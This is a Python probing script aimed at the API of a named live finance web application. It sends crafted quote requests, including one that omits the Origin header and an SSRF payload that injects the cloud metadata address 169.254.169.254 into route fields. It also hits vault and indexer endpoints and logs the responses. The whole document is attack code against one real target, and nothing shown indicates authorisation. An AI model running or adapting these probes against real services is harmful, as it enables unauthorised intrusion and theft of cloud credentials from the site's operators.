#!/usr/bin/env python3
import os, json, time, urllib.request, urllib.error
OUT='/tmp/out5'; FILES=OUT+'/files'; os.makedirs(FILES, exist_ok=True)
LOG=open(OUT+'/out.txt','w')
def P(*a):
    s=' '.join(str(x) for x in a); print(s); LOG.write(s+'\n'); LOG.flush()
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'
def fetch(method, url, headers=None, data=None, timeout=25):
    h={'User-Agent':UA,'Accept':'*/*'}
    if headers: h.update(headers)
    req=urllib.request.Request(url, method=method, headers=h, data=data)
    try:
        r=urllib.request.urlopen(req, timeout=timeout); body=r.read(); code=r.status; hd=r.headers
    except urllib.error.HTTPError as e:
        body=e.read(); code=e.code; hd=e.headers
    except Exception as e:
        return None, {}, b'', 'ERR '+repr(e)[:200]
    hs={}
    for k,v in hd.items(): hs.setdefault(k.lower(),[]).append(v)
    return code, hs, body, 'ok'
APP='https://app.infrastructure.finance'
ORIG={'Origin':APP}
W='4rXteUmbxiXvgLqP14eQwtqkLyVNXVCBHnXyLQ9vZkSh'
MINT='dawn7ZUF7h7anFuEsDdAU1Y3HYwikwqNMAENZsQJdNL'
P('### DAWN PROBE9 START', time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()))
posts=[('no_origin',{}, {'route':{},'amountIn':'1','sender':W,'recipient':W}),
 ('route_empty',ORIG, {'route':{},'amountIn':'1','sender':W,'recipient':W}),
 ('route_ssrf',ORIG, {'route':{'url':'http://169.254.169.254/','tokenIn':'http://169.254.169.254/','tokenOut':'http://169.254.169.254/','chain':'solana'},'amountIn':'1','sender':W,'recipient':W}),
 ('route_mints',ORIG, {'route':{'tokenIn':MINT,'tokenOut':'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v','amountIn':'1000000'},'amountIn':'1','sender':W,'recipient':W}),
 ('flat',ORIG, {'tokenIn':MINT,'tokenOut':'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v','amountIn':'1','sender':W,'recipient':W})]
for nm,h,b in posts:
    hh=dict(h); hh['Content-Type']='application/json'
    code,hs,bb,note=fetch('POST',APP+'/api/quote',hh,json.dumps(b).encode())
    P('Q %-12s -> %s %s' % (nm, code, bb[:700].decode('utf-8','replace').replace('\n',' ')))
for nm,u in [('prices','/api/prices/gas'),('prices_post','/api/prices/gas')]:
    code,hs,bb,note=fetch('GET' if nm=='prices' else 'POST',APP+u,ORIG)
    P('Q %-12s -> %s %s' % (nm, code, bb[:200].decode('utf-8','replace').replace('\n',' ')))
for nm,u,h in [('loopscale_lend_noorigin','/api/loopscale/lend-vaults',{}),('loopscale_earn_noorigin','/api/loopscale/earn-vaults',{}),('indexer_post','/api/indexer',{})]:
    code,hs,bb,note=fetch('POST' if 'indexer' in nm else 'GET',APP+u,dict(h,**{'Content-Type':'application/json'}),b'{}')
    P('Q %-24s -> %s %s' % (nm, code, bb[:150].decode('utf-8','replace').replace('\n',' ')))
P('### DAWN PROBE9 DONE')
LOG.close()
